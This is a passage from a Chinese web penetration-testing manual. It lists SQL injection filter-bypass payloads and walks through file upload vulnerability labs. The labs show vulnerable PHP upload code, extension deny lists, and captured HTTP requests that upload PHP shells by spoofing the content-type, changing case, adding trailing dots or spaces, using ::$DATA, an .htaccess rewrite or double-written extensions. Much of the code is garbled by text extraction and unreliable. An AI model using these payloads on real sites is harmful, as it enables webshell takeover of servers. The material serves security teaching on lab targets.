/\*!40000union\*//\!\*!40000select\*/1,2 $\% 0$ aunion%Oaselect 1,2 $\% 250$ aunion%250aselect 1,2 $\% 09$ union%O9select 1,2 $\% 0$ caunion%Ocselect 1,2 $\% 0$ daunion%Odselect 1,2 $\% 0$ baunion%Obselect 1,2 $\% 0$ d%ounion%Od%Oaselect 1,2  
--+%d%ounion--+%d%oselect--+%d%oal, --+%d%oal2  
/\*!12345union\*//\!\*!12345select\*/1,2;  
/\*中文\*/union/*中文\*/select/*中文\*/1,2;  
/\* \*/union/* \*/ \*/select/ \*/1,2;  
/\*!union\*//\!\*!00000all\*//\!\*!00000select\*/1,2 

# 2. 文件上传漏洞

# 2.1. 描述

文件上传漏洞是指由于程序员未对上传的文件进行严格的验证和过滤，而导致的用户可以越过其本身权限 向服务器上传可执行的动态脚本文件。如常见的头像上传，图片上传，oa办公文件上传，媒体上传，允许 用户上传文件，如果过滤不严格，恶意用户利用文件上传漏洞，上传有害的可以执行脚本文件到服务器中， 可以获取服务器的权限，或进一步危害服务器。 

# 2.2. 危害

非法用户可以上传的恶意文件控制整个网站，甚至是控制服务器，这个恶意脚本文件，又被称为 webshell， 上传 webshell 后门 很方便地查看服务器信息，查看目录，执行系统命令等。 

# 2.3. 有关文件上传的知识

# 文件上传的过程

客户端 选择发送的文件 $- \rangle$ 服务器接收->网站程序判断->临时文件->移动到指定的路径 

服务器 接收的资源程序 

服务器接收资源代码 

```php
<?php
if ($$_FILES["file"]["error"] > 0)
{
echo "Error: ". $_FILES["file"},{"error"]. "<br />";
}
else
{
echo "Upload: ". $_FILES["file"},{"name"]. "<br />";
echo "Type: ". $_FILES["file"},{"type"]. "<br />";
echo "Size: ". ($$_FILES["file"},{"size"] / 1024). "<Kb<br />";
echo "Stored in: ". $_FILES["file"},{"tmp_name)];
}
?> 
```

客户端文件上传的代码 

```txt
<html>
<head></head>
<body>
<form action="upload.php" method="post" enctype="multipart/form-data">
    <label for="file">Filename:</label>
    <input type="file" name="file" id="file" />
    <br />
    <input type="submit" name="submit" value="Submit" />
</form>
</body>
</html> 
```

# 文件上传代码

文件上传时会返回一些代码 返回客户端 客户端根据这些值判断上传是否正常 

值：0; 没有错误发生，文件上传成功。 

值：1; 上传的文件超过了 php.ini 中 upload_max_filesize 选项限制的值。 

值：2; 上传文件的大小超过了 HTML 表单中 MAX_FILE_SIZE 选项指定的值。 

值：3; 文件只有部分被上传。 

值：4; 没有文件被上传。 

# 文件上传漏洞

文件上传漏洞分为 直接文件上传，这种漏洞类型是属于高危漏洞的一种，能直接 getshell，而且没有任 何限制，攻击者很容易通过上传点，获取网站的控制权限，另外一种是有条件的上传漏洞，这种漏洞一般 是开发者经验不足，对文件上传做了简单的限制，如简单的前端认证，文件头文件检测，这种检测行为， 可以完全绕过的，另外一个方面就是权限认证没处理，没有对文件上传页面进行权限认证，匿名者就能访 问上传文件，上传网页后门到网站目录，控制整个网站，还有一些上传逻辑有问题，导致文件上传可以被 绕过，上传后门到网站上。有的文件上传漏洞则是通过中间件或者系统特性上传可以被服务器解析脚本文 件，从而导致网站可被控制。 

# 文件上传漏洞的修复方案

在网站中需要存在上传模块，需要做好权限认证，不能让匿名用户可访问。 

. 文件上传目录设置为禁止脚本文件执行。这样设置即使被上传后门的动态脚本也不能解析，导致攻击 者放弃这个攻击途径。 

设置上传白名单，白名单只允许图片上传如，jpg png gif 其他文件均不允许上传 

上传的后缀名，一定要设置成图片格式如 jpg png gif 

# 2.4. 文件上传的攻击方法

寻找测试网站的文件上传的模块，常见 头像上传，修改上传，文件编辑器中文件上传，图片上传、媒体上 传等，通过抓包上传恶意的文件进行测试，上传后缀名 asp php aspx 等的动态语言脚本，查看上传时的 返回信息，判断是否能直接上传，如果不能直接上传，再进行测试上传突破，例如上传文件的时候只允许 图片格式的后缀，但是修改文件时，却没有限制后缀名，图片文件可以修改成动态语言格式如 php，则可 能访问这个文件的 URL直接 getshell，可以控制网站。 

# 2.5. 常见的网站文件后缀名

可执行脚本的文件后缀名，可被网站目录解析。以下是常见的后缀名 

asp 

asa 

cdx 

```txt
cer   
php   
aspx   
ashx   
jsp   
php3   
php.   
shtn   
phtn 
```

有些网站会对 asp或者 php进行过滤转成空可用这些后缀名。 

```txt
aspasp asaspp 
```

```txt
phpphp 
```

# 2.5.1. 任意文件上传漏洞

任意文件上传漏洞又名文件直接上传漏洞 这种漏洞危害极大，如果攻击者能直接上传恶意脚本到网站存放 的目录，且这个目录可解析动态脚本语言，那么攻击者就能够直接获取网站权限，甚至进一步权限提升， 控制服务器。 

# 2.5.2. 任意文件上传代码分析

直接获取文件名 把上传的临时文件移动到 hackable/uploads 目录下 

```php
<?php
if( asset( $POST[ 'Upload' ]) ) {
// Where are we going to be writing to?
$target_path = DVWA_web_PAGE_TO_ROOT . "hackable/uploads/";
$target_path .= dirname( $FILES[ 'uploaded'] [ 'name' ] );
// Can we move the file to the upload folder?
if( !move上传ied_file( $FILES[ 'uploaded'] [ 'tmp_name' ], $target_path ) ) {
// No
echo "<pre>Your image was not uploaded.</pre>";
}
else {
// Yes!
echo "<pre>{target_path} successfully uploaded!";
}
} 
```

直接上传文件 网页会返回路径 访问 url即可 getshell 

ww.c3moon.com/vulnerabilities/upload/# 

![](image_渗透测试手册WEB安全漏洞/56ec49dc2405d2d15354525aa3df18df3b2cc7272ccd844cd633b45b41c51a7a.jpg)


上传的文件可以改成其他恶意脚本或者后门，如中国菜刀一句话，后门大马。即可获得 webshell。 

![](image_渗透测试手册WEB安全漏洞/8ceef7a1a6b299ccbcce14d046a9c330ae5fdaf0369eea2cdfbd4e34ec31f520.jpg)


<table><tr><td>System</td><td>Windows NT 12SERVER-1 6.2 build 9200</td></tr><tr><td>Build Date</td><td>Jan 6 2011 17:26:08</td></tr><tr><td>Configure Command</td><td>cscript /nologo configure.js &quot;--enable-snapshot-build&quot; &quot;--enable-debug-pack&quot; &quot;--with-snapshot-template=d:\php-sdk\snap_5_2\vc6\x86\template&quot; &quot;--with-php-build=d:\php-sdk\snap_5_2\vc6\x86\php_build&quot; &quot;--with-pdo-oci=D:\php-sdk\oracle\instantclient10\sdk,shared&quot; &quot;--with-oci8=D:\php-sdk\oracle\instantclient10\sdk,shared&quot; &quot;--without-pi3web&quot;</td></tr><tr><td>Server API</td><td>CGI/FastCGI</td></tr><tr><td>Virtual Directory Support</td><td>enabled</td></tr><tr><td>Configuration File (php.ini) Path</td><td>C:\Windows</td></tr><tr><td>Loaded Configuration File</td><td>C:\BtSoft\php\52\php.ini</td></tr></table>

# 2.5.3. 绕过前端 js 检测上传

在文件上传时，用户选择文件时，或者提交时，有些网站会对前端文件名进行验证，一般检测后缀名，是 否为上传的格式。如果上传的格式不对，则弹出提示文字。此时数据包并没有提交到服务器，只是在客户 端通过 js文件进行校验，验证不通过则不会提交到服务器进行处理。 

![](image_渗透测试手册WEB安全漏洞/b1da11fca868dae7f845baa7ddc56f007d8df9034b7e1dfe70ac20fc087e6ad0.jpg)


# 2.5.4. 绕过 js 检测方法

按 F12使用网页审计元素，把校验的上传文件后缀名文件删除，即可上传。 

 把恶意文件改成 js允许上传的文件后缀，如jpg、gif、png 等，再通过抓包工具抓取 post的数据包， 把后缀名改成可执行的脚本后缀如 php 、asp、jsp、net等。即可绕过上传。 

删除 js文件 

```txt
<li> </li>
<li>
    ::marker
    <h3>上传区</h3>
    <form enctype="multipart/form-data" method="post" onsubmit="return checkFile"/>
    <p>请选择要上传的图片：</p>
    <p>
        <input class="input_file" type="file" name="upload_file">
            空白
        <input class="button" type="submit" name="submit" value="上传">
            </p>
        </form>
    </div id="msg"> </div>
    </div id="img"> </div>
</ol>
</li> 
```

# 抓包修改后缀名

POST /Pass-01/index.php HTTP/1.1   
Host: 192.168.0.145:82   
User-Agent: Mozilla/5.0 (Windows NT 10; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0   
Accept: text/html, application/xhtml+xml, application/xml; q=0.9, image/webp, /*;q=0.8   
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2   
Accept-Encoding: gzip, deflate   
Content-Type: multipart/form-data; boundary $=$ 21644493537393522693155913603   
Content-Length: 367   
Origin: http://192.168.0.145:82   
Connection: close   
Referer: http://192.168.0.145:82/Pass-01/index.php   
Upgrade-Insecure-Requests: 1 $21644493537393522693155913603$ Content-Disposition: form-data; name $\equiv$ "upload_file"; filename "shell.php"   
Content-Type: image.jpeg   
<?php   
phpinfo(); $21644493537393522693155913603$ Content-Disposition: form-data; name $\equiv$ "submit"   
上传 $21644493537393522693155913603--$ 

# 2.5.5. 前端 js检测后缀代码分析

客户段 html上传文件时会调用 checkFile函数，首先获取文件后缀名。如果文件为空，则弹出“请选择 要上传的文件”，如果文件不为空，获取上传的文件后缀名不 .jpg、.png 、.gif其中一种则提示“改文 件不允许上传”，上传失败。 

# 代码

```javascript
function checkFile(){ var file \(=\) document.getElementsByTagName('upload_file'[0].value; if (file \(= =\) null || file \(= = = = = = = = = = = = = = = = = = = = = = = = = =）{ alert("请选择要上传的文件！"); return false; } //定义允许上传的文件类型 var allow_ext \(= \text{".jpg|.png|.gif"}\) . //提取上传文件的类型 var ext_name \(=\) file.substring(file.lastIndexOf("\\")); //判断上传文件类型是否允许上传 if(allow_ext.indexof(ext_name \(^+\) "I") \(= = -1\) { var errMsg \(=\) "该文件不允许上传，请上传" \(^+\) allow_ext + "类型的文件，当前文件类型为：" \(^+\) ext_name; alert(errMsg); return false; 16 }   
17 } 
```

# 2.5.6. 绕过 contnet-type 检测上传

有些上传模块，会对 http的类型头进行检测，如果是图片类型，允许上传文件到服务器，否则返回上传失 败。因为服务端是通过 content-type 判断类型，content-type 在客户端可被修改。则此文件上传也有可 能被绕过的风险。 

# 2.5.7. 分析 content-type 漏洞代码

首先进行 submit 提交判断，再检测文件类型如果是 image/jpeg 或者 image/png 

即允许上传。 

```txt
$is_upload = false;
$msg = null;
if (asset($POST['submit'])) {
if (file_exists(Upload_PATH)) {
if ($$_FILES['upload_file'])['type'] == 'image/jpeg') || ($$_FILES['upload_file'])['type'] == 'image/png') || ($$temp_file = $_FILES['upload_file'])['tmp_name'];
$img path = UPGLOAD_PATH . '/'. $ FILES['upload file']
if (move_upload_file($temp_file, $img_path)) {
$is_upload = true;
} else {
$msg = '上传出错!';
}
} else {
$msg = '文件类型不正确，请重新上传!";
}
} else {
$msg = UPGLOAD_PATH. '文件夹不存在，请手工创建!";
}
} 
```

# 2.5.8. content-type 检测上传攻击

上传文件,脚本文件，抓包把 content-type 修改成 image/jpeg 即可绕过上传。 

https://www.runoob.com/http/http-content-type.html 

![](image_渗透测试手册WEB安全漏洞/331bb63ce242a5b3a4bb991587438b8147f7babd57227aa8b2f758b89160f3f3.jpg)



修改后 Content-Type: image/jpeg


POST /Pass-02/index.php?action=show_code HTTP/1.1  
Host: 192.168.0.145:82  
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0  
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,/*;q=0.8  
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2  
Accept-Encoding: gzip, deflate  
Content-Type: multipart/form-data; boundary $=$ -106474772933561198792733322565  
Content-Length: 381  
Origin: http://192.168.0.145:82  
Connection: close  
Referer: http://192.168.0.145:82/Pass-02/index.php?action=show_code  
Upgrade-Insecure-Requests: 1  
______________________106474772933561198792733322565  
ContentDisposition: form-data; name="upload_file"; filename="shell.php"  
Content-Type: image.jpeg  
<?phpphpinfo();?>______________________106474772933561198792733322565  
ContentDisposition: form-data; name="submit"  
上传______________________106474772933561198792733322565-- 

# 2.5.9. 绕过黑名单上传

上传模块，有时候会写成黑名单限制，在上传文件的时获取后缀名，再把后缀名与程序中黑名单进行检测， 如果后缀名在黑名单的列表内，文件将禁止文件上传。 

# 2.5.10. 黑名单代码分析

首先是检测 submit是否有值，获取文件的后缀名，进行黑名单对比，后缀名不在黑名单内，允许上传。 

```txt
$is_upload = false;
$msg = null;
if (asset($Post['submit'])) {
if (file exists(Upload_PATH)) {
$deny_ext = array{'asp', 'aspx', '.php', '.jsp');
$file_name = trim($FILES['upload_file'])['name']);
$file_name = deldot($file_name); //删除文件名末尾的点
$file_ext = strrchr($file_name, '.');
$file_ext = strtok($file_ext); //转换为小写
$file_ext = strstr('/data', '', $file_ext); //去除字符串::$DATA
$file_ext = trim($file_ext); //收尾去空
if (!in_array($file_ext, $deny_ext)) {
$temp_file = $FILES['upload_file']['tmp_name'];
$img_path = upload_PATH('./date("YmdHis").rand(1000,9999)'); $file_ext;
if (move上传eded_file($temp_file, $img_path)) {
$is_upload = true;
} else {
$msg = '上传出错!';
}
} else {
$msg = '不允许上传.asp,.aspx,.php,.jsp后缀文件!";
}
} else {
$msg = Upload_PATH . '文件夹不存在，请手工创建！';
} 
```

# 2.5.11. 绕过黑名单上传的攻击

上传图片时，如果提示不允许 php、asp这种信息提示，可判断为黑名单限制，上传黑名单以外的后缀名即 可。 

在 iis里 asp禁止上传了，可以上传 asa cer cdx这些后缀，如在网站里允许.net执行 可以上传 ashx代 替 aspx。如果网站可以执行这些脚本，通过上传后门即可获取webshell。 

在不同的中间件中有特殊的情况，如果在 apache 可以开启 application/x-httpd-php 

在 AddType application/x-httpd-php .php .phtml .php3 

后缀名为 phtml 、php3 均被解析成 php 有的apache版本默认就会开启。 

上传目标中间件可支持的环境的语言脚本即可，如.phtml、php3。 

![](image_渗透测试手册WEB安全漏洞/f606f5883597897aa52d45fc5c8c91219f8932ca25842110637d885f3e11502a.jpg)


# 2.5.12. htaccess 重写解析绕过上传

上传模块，黑名单过滤了所有的能执行的后缀名,如果允许上传.htaccess。htaccess 文件的作用是 可以 帮我们实现包括：文件夹密码保护、用户自动重定向、自定义错误页面、改变你的文件扩展名、封禁特定 IP地址的用户、只允许特定 IP地址的用户、禁止目录列表，以及使用其他文件作为 index 文件等一些功 能。 

在 htaccess 里写入 SetHandler application/x-httpd-php 则可以文件重写成 php 文件。要 htaccess 的 规则生效 则需要在 apache开启 rewrite重写模块，因为apache是多数都开启这个模块，所以规则一般都 生效。 

yucst.sv 

#LoadModule reqtimeout module modules/mod_reqtimeout.so 

LoadModule rewrite modulemodules/modrewrite.so 

#Loadvoduie sed moduiemoduies/mod sed.so 

#LoadModule session module modules/mod_session.so 

#LoadModule session_cookie_module modules/mod_session_cookie.so 

#LoadModule session_crypto_modulemodules/mod_session_crypto.so 

#LoadModule session dbd module modules/mod session dbd.so 

LoadModule setenvif modulemodules/mod setenvif.so 

# 2.5.13. 黑名单上传代码分析

![](image_渗透测试手册WEB安全漏洞/c57489ee55293c4eac1281a471dac433465d702f396ba1b4db86b43647b6078b.jpg)


如果 submit 有值，$deny_ext $=$ array(".php",".php5",".php4",".php3",".php2","php1",".html",".htm",".phtml",".pht",".pHp",". pHp5",".pHp4",".pHp3",".pHp2","pHp1",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",". jsv",".jspf",".jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",". asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",". aSmx",".cEr",".sWf",".swf"); 

上传的文件后缀名在列表内禁止上传。包括了所有的执行脚本。 

# 2.5.14. htaccess 重写解析攻击

上传.htaccess 到网站里.htaccess 内容是 

```htaccess
<FilesMatch "jpg"> SetHandler application/x-htppd-php </FilesMatch> 
```

再上传恶意的 jpg 到.htaccess 相同目录里，访问图片即可获取执行脚本。 

<table><tr><td>192.168.0.145:82/upload/shell.jpg</td><td>器</td><td>目</td><td>…</td><td>☆</td></tr></table>

<table><tr><td>PHP Version 5.5.38</td><td>php</td></tr></table>

<table><tr><td>System</td><td>Linux 7cc88b0a8a50 5.4.0-73-generic #82~18.04.1-Ubuntu SMP Fri Apr 16 15:10:02 UTC 2021 x86_64</td></tr><tr><td>Build Date</td><td>Aug 10 2016 21:02:47</td></tr><tr><td>Configure Command</td><td>&#x27;/configure&#x27; &quot;--with-config-file-path=/usr/local/etc/php&#x27; --with-config-file-scan- dir=/usr/local/etc/php/conf.d&#x27; &quot;--disable-cgi&#x27;--enable-ftp&#x27;--enable-mbstring&#x27; &quot;--enable-mysqlnd&#x27;--with-curl&#x27;--with-libedit&#x27;--with-openssl&#x27;--with-zlib&#x27;-- with-apxs2&#x27;</td></tr><tr><td>Server API</td><td>Apache 2.0 Handler</td></tr><tr><td>Virtual Directory Support</td><td>disabled</td></tr><tr><td>Configuration File (php.ini) Path</td><td>/usr/local/etc/php</td></tr><tr><td>Loaded Configuration File</td><td>/usr/local/etc/php/php.ini</td></tr><tr><td>Scan this dir for additional .ini files</td><td>/usr/local/etc/php/conf.d</td></tr><tr><td>Additional .ini files parsed</td><td>/usr/local/etc/php/conf.d/docker/php-ext-exif.ini, /usr/local/etc/php/conf.d /docker/php-ext-gd.ini, /usr/local/etc/php/conf.d/php.ini</td></tr><tr><td>PHP API</td><td>20121113</td></tr><tr><td>PHP Extension</td><td>20121212</td></tr><tr><td>Zend Extension</td><td>220121212</td></tr><tr><td>Zend Extension Build</td><td>API220121212,NTS</td></tr><tr><td>PHP Extension Build</td><td>API20121212,NTS</td></tr></table>

重点 fck编辑器 

# 2.5.15. 大小写绕过上传

有的上传模块 后缀名采用黑名单判断，但是没有对后缀名的大小写进行严格判断，导致可以更改后缀大小 写可以被绕过。如 PHP、 Php、 phP、pHp 

# 2.5.16. 黑名单大小写绕过代码分析

```javascript
$is_upload = false;
$msg = null;
if (asset($Post['submit'])) {
if (file_exists(Upload_PATH)) {
$deny_ext = array(".php",".php5",".php4",".php3",".php2",".htm1",".htm",".phtm1",".pht",".pHp",".pHp5",".pH
$.file_name = trim($FILES['upload_file'])['name']);
$.file_name = deldot($file_name); //删除文件名末尾的点
$.file_ext = strchr($file_name, '');
$.file_ext = strstr($FILE_ext); //去除字符串::$DATA
$.file_ext = trim($file_ext); //首尾去空
if (!in_array($file_ext, $deny_ext)) {
$.temp_file = $_FILES['upload_file']['tmp_name'];
$.img_path = UPGALPATH('/'.date("YmdHis").rand(1000,9999).$file_ext;
if (move上传aded_file($temp_file, $img_path)) {
$.is_upload = true;
} else {
$.msg = '上传出错!';
}
} else {
$.msg = '此文件类型不允许上传!";
}
} else {
$.msg = UPGAL_PATH . '文件夹不存在，请手工创建!";
}
} 
```

获取文件后缀名进行判断，如果后缀在这个字典里就禁止上传。 

```javascript
$deny_ext
array(".php",".php5",".php4",".php3",".php2",".htm1",".htm",".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Htm1",".Htm",".pHtm1",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jtm1",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtm1",".asp",".aspx",".asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",".sWf",".swf",".htaccess");
); 
```

# 2.5.17. 黑名单大小写绕过攻击

仔细阅读黑名单，查看是否有被忽略的后缀名，当前可以使用 phP绕过 

![](image_渗透测试手册WEB安全漏洞/90990092cadd16e260ddab26b7f8a3dc597701bebca69f7b67473bea1ca96f32.jpg)


# 2.5.18. 空格绕过上传

在上传模块里，采用黑名单上传，如果没有对空格进行去掉可能被绕过。 

# 2.5.19. 空格绕过上传代码分析

```txt
$is_upload = false;
$msg = null;
if (asset($POST['submit'])) {
if (file_exists(Upload_PATH)) {
$sdeny_ext = arrayelyn,\*.php5",".php4",".php3",".php2",".htm1",".htm",".phtm1",".pht",".php",".pHp5",".pHp4"
$file_name = $_FILES['upload_file']['name'];
$file_name = deldot$file_name);//删除文件名末尾的点
$file_ext = strchr$file_name, '.');
$file_ext = strtok($file_ext); //转换为小写
$file_ext = strstr('::$DATA', '', $file_ext); //去除字符串::$DATA
if (!in_array($file_ext, $deny_ext)) {
$temp_file = $_FILES['upload_file']['tmp_name'];
$img_path = UPLOAD_PATH./'.date("YmdHis").rand(1000,9999).$file_ext;
if (move上传oded_file($temp_file,$img_path)) {
$is_upload = true;
} else {
$msg = '上传出错!';
}
} else {
$msg = '此文件不允许上传';
}
} else {
$msg = UPLOAD_PATH . '文件夹不存在，请手工创建！';
}
} 
```

检测 submit后 上传目录存在时，进入黑名单判断。如果文件后缀名在黑名单里。不允许上传，但是文件 后缀名，没有过滤空格，可以添加空格绕过。 

# 2.5.20. 空格绕过上传攻击

# 抓包上传，在后缀名后添加空格

POST /Pass-06/index.php?action=show_code HTTP/1.1  
Host: 192.168.0.145:82  
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0  
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,/*;q=0.8  
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2  
Accept-Encoding: gzip, deflate  
Content-Type: multipart/form-data; boundary $=$ 34584674191080341538864685963  
Content-Length: 364  
Origin: http://192.168.0.145:82  
Connection: close  
Referer: http://192.168.0.145:82/Pass-06/index.php?action=show_code  
Upgrade-Insecure-Requests: 1  
__________34584674191080341538864685963  
Content-Disposition: form-data; name="upload_file"; filename="shell.jpg"  
Content-Type: image.jpeg  
<?phpphpinfo();  
?>34584674191080341538864685963  
Content-Disposition: form-data; name="submit"  
上传34584674191080341538864685963-- 

# 2.5.21. 利用 windows 系统特征绕过上传

在 windows中文件后缀名. 系统会自动忽略.所以 shell.php. 像shell.php 的效果一样。所以可以在文件 名后面机上.绕过。 


2.5.22. windows 系统特征绕过漏洞分析源码


```powershell
$is_upload = false;
$msg = null;
if (isset($POST['submit'])) {
if (file_exists(Upload_PATH)) {
$deny_ext = array(".\php",".\php5",".\php4",".\php3",".\php2",".htm1",".htm",".phtm",".pht",".php",".pHp5",".pHp4"
$file_name = trim($FILES['upload_file'])['name']);
$file_ext = strstr($file_name, '');
$file_ext = strtok($file_ext); //转换为小写
$file_ext = strstr('/data','', $file_ext); //去除字符串::$DATA
$file_ext = trim($file_ext); //首尾去空
if (!in_array($file_ext, $deny_ext)) {
$temp_file = $_FILES['upload_file']['tmp_name'];
$imag_path = UPGoad_PATH.'/'.$file_name;
if (move上传ased_file($temp_file, $img_path)) {
$is_upload = true;
} else {
$msg = '上传出错!';
}
} else {
$msg = '此文件类型不允许上传!';
}
} else {
$msg = UPGoad_PATH . '文件夹不存在，请手工创建!";
}
} 
```

同样是黑名单禁止上传，但是可以上传.php.这种文件后缀。 

# 2.5.23. windows 系统特征绕过攻击


抓包修改在后缀名后加上.即可绕过。


POST /Pass-07/index.php?action=show_code HTTP/1.1  
Host: 192.168.0.145:82  
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0  
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,/*:*q=0.8  
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2  
Accept-Encoding: gzip, deflate  
Content-Type: multipart/form-data; boundary $=$ -30269384792177592399687632510  
Content-Length: 364  
Origin: http://192.168.0.145:82  
Connection: close  
Referer: http://192.168.0.145:82/Pass-07/index.php?action=show_code  
Upgrade-Insecure-Requests: 1  
-30269384792177592399687632510  
ContentDisposition: form-data; name="upload_file"; filename="shell.jpg."  
Content-Type: image.jpeg  
<?php  
phpinfo();  
?>  
-30269384792177592399687632510  
ContentDisposition: form-data; name="submit"  
上传  
-30269384792177592399687632510-- 

# 2.5.24. NTFS 交换数据流::$DATA 绕过上传

如果后缀名没有对::$DATA进行判断，利用 windows系统 NTFS特征可以绕过上传。 

# 2.5.25. NTFS 交换数据流::$DATA 代码分析

```txt
$is_upload = false;
$msg = null;
if (asset($Post['submit'])) {
if (file_exists(Upload_PATH)) {
$deny_ext = array("php",".php5",".php4",".php3",".php2",".htm1",".htm",".phtml",".pht",".php",".pHp5",".pHp4"
$file_name = trim($FILES['upload_file'])['name']);
$file_name = deldot($file_name); //删除文件名末尾的点
$file_ext = strchr($file_name, ':');
$file_ext = strtok($file_ext); //转换为小写
$file_ext = trim($file_ext); //首尾去空
if (!in_array($file_ext, $deny_ext)) {
$temp_file = $FILES['upload_file']['tmp_name'];
$img_path = UPGLOAD_PATH('./.date("YmdHis").rand(1000,9999).$file_ext;
if (move上传ated_file($temp_file, $img_path)) {
$is_upload = true;
} else {
$msg = '上传出错!';
}
} else {
$msg = '此文件类型不允许上传!";
}
} else {
$msg = UPGLOAD_PATH . '文件夹不存在,请手工创建!";
}
} 
```

$deny_ext 

array(".php",".php5",".php4",".php3",".php2",".html",".htm",".phtml",".pht",".pHp",".pHp5",". pHp4",".pHp3",".pHp2",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",". jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",".asa",".asax",". ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",". sWf",".swf",".htaccess"); 

同样用黑名单过滤后缀名。但是程序中没有对::$DATA进行过滤可以添加::$DATA绕过上传。 

# 2.5.26. NTFS 交换数据流::$DATA 攻击绕过上传

burpsuite 抓包，修改后缀名为 php::$DATA 

```html
POST /Pass-08/index.php?action=show_code HTTP/1.1
Host: 192.168.0.178
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win4; rs4; rr8.0) Gecko/20100101 Firefox/88.0
Accept: text/html,application/xhtml,application/xml;q=0.9; image/webp.*; q=0.8
Accept-Language: zh-CX,zh;q=0.8, zh-Ti;q=0.7, zh-Hk;q=0.5, en-US;q=0.3, en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: multipart/form-data; boundary
Content-Length: 369
Origin http://192.168.0.178
Connection: close
Referer: http://192.168.0.178/(Pass-08/index.php?action=show_code
Upgrade-Insecure-Requests): 1
--3556123142545154913529087916
Content-Disposition: form-data; name="upload_file"; filename="sholl.php";$DATA"
Content-Type: image.jpeg
<php
phpinfo();?
Content-Disposition: form-data; name="submitt"
上传
--3556123142545154913529087916--
<Div id="uploadpanel">
<a>
<Div>id="img"/>
<img src="/./load/202106061458093351.php:$data" width="250px" />
</Div>
</div> 
```

NB>下载>upload-labs-env-win-0.1>upload-labs-env>WwW>upload 

![](image_渗透测试手册WEB安全漏洞/764788a43615dc58271a733db98a0851f6a6f3cbcf83ef3f2875a0569c6ad249.jpg)


202106061458 

093351.php 

# 2.5.27. 利用 windows 环境的叠加特征绕过上传

在 windwos 中如果上传文件名 moonsec.php:.jpg 的时候，会在目录下生产空白的文件名 moonsec.php 再利用 php和 windows环境的叠加属性， 

以下符号在正则匹配时相等 

双引号" 等于 点号. 

大于符号> 等于 问号? 

小于符号< 等于 星号* 

文件名.<或文件名.<<<或文件名.>>>或文件名. $\gamma > \gamma$ <空文件名 

# 2.5.28. 黑名单源码分析

```txt
$is_upload = false;
$msg = null;
if (asset($Post['submit'])) {
if (file_exists(Upload_PATH)) {
$deny_ext = array("php",".php5",".php4",".php3",".php2",".htm1",".htm",".phtml",".pht",".pHp",".pHp5",".pH");
$file_name = trim($FILES['upload_file'])['name']);
$file_name = deldot($file_name); //删除文件名末尾的点
$file_ext = strtok($file_name, '.');
$file_ext = strtok($file_ext); //转换为小写
$file_ext = strstr($FILE_ext, ':', $FILE_ext); //去除字符串: $$DATA
$file_ext = trim($file_ext); //首尾去空
if (!in_array($file_ext, $deny_ext)) {
$temp_file = $_FILES['upload_file']['tmp_name'];
$img_path = UPLOAD_PATH('./'.file_name};
if (move上传ued_file($temp_file, $img_path)) {
$is_upload = true;
} else {
$msg = '上传出错!';
}
} else {
$msg = '此文件类型不允许上传!';
}
} else {
$msg = UPLOAD_PATH . '文件夹不存在,请手工创建!';
}
} 
```

同样是黑名单匹配，把.去掉 把空格也过滤了。::$data也过滤了。 

# 2.5.29. 利用 windows环境的叠加特征绕过上传攻击

首先抓包上传 a.php:.php上传会在目录里生成 a.php空白文件，接着再次提交把 

# a.php 改成 a.>>>

![](image_渗透测试手册WEB安全漏洞/38619cd9b74324bed6ae8e98c2d728fdc114d710263f75a78d8582d909e55385.jpg)


# 2.5.30. 双写后缀名绕过上传

在上传模块，有的代码会把黑名单的后缀名替换成空，例如 a.php 会把php 替换成空，但是可以使用双写 绕过例如 asaspp，pphphp，即可绕过上传。 

# 2.5.31. 文件上传双写绕过漏洞分析

![](image_渗透测试手册WEB安全漏洞/d5008ced1f6d4778be66d9f1bf8301d8a79d11610a22912670eca8c605aeecea.jpg)


同样是黑名单过滤。str_ireplace对上传的后缀名是黑名单内的字符串转换成空。 

# 2.5.32. 文件上传双写绕过攻击

# 抓包上传，把后缀名改成 pphphp 即可绕过上传

![](image_渗透测试手册WEB安全漏洞/53d6b475f7deb50a81518f4b9c5e2d0fc697d0b4f2154ebe15b1ef2bb390d6e6.jpg)


# 2.5.33. 目录可控%00 截断绕过上传

以上都是一些黑名单被绕过的，如果黑名单上传检测后，没有限定后缀名，绕过的方法很多，与黑名单相 对的就是白名单，使用白名单验证会相对比较安全，因为只允许指定的文件后缀名。但是如果有可控的参 数目录，也存在被绕过的风险。 

# 2.5.34. 上传参数目录可控代码分析

![](image_渗透测试手册WEB安全漏洞/f1cb34a262e216faab787688a996435240ea08f3eeb1a9cf6a6f226440331a0f.jpg)


